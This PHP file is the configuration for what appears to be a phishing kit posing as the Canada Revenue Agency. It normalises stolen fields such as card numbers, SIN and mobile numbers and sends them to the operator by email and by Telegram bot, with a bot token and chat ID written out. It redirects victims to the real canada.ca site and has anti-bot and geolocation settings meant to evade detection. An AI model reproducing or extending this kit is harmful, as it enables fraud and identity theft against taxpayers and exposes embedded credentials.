<?php
error_reporting(0);
// @Kr3pto on telegram
$ip = $_SERVER['REMOTE_ADDR'];

foreach (['username','ccnum','cardnumber','clientnumber','sin','mobile'] as $k) {
    if (isset($_POST[$k])) $_POST[$k] = preg_replace('/\s+/', '', $_POST[$k]);
}

$to = "email@email.com";
$saveonhost = 1;
$ExitLink = "https://www.canada.ca/en/revenue-agency.html";

$One_Time_Access = 0;
$internal_antibot = 0;
$enable_killbot = 0;
$killbot_key = '';
$external_antibot = 0;
$apikey = '';
$mobile_lock = 0;
$CA_lock = 1;

$telegram_delivery = 1;
$bot_token = '8794042693:AAH6jR4CjWHH2vVvy2s_5FdRAF20hcKGQFc';
$chat_id = '7507967722';

$enable_captcha = 1;
$site_key = '6Lc8rNktAAAAAB7qYcFKbDIOIeVxRvZvGFBXhclI';
$secret_key = '6Lc8rNktAAAAAPHplvkcPwThvBLswvfoY8TeRI6p';
?>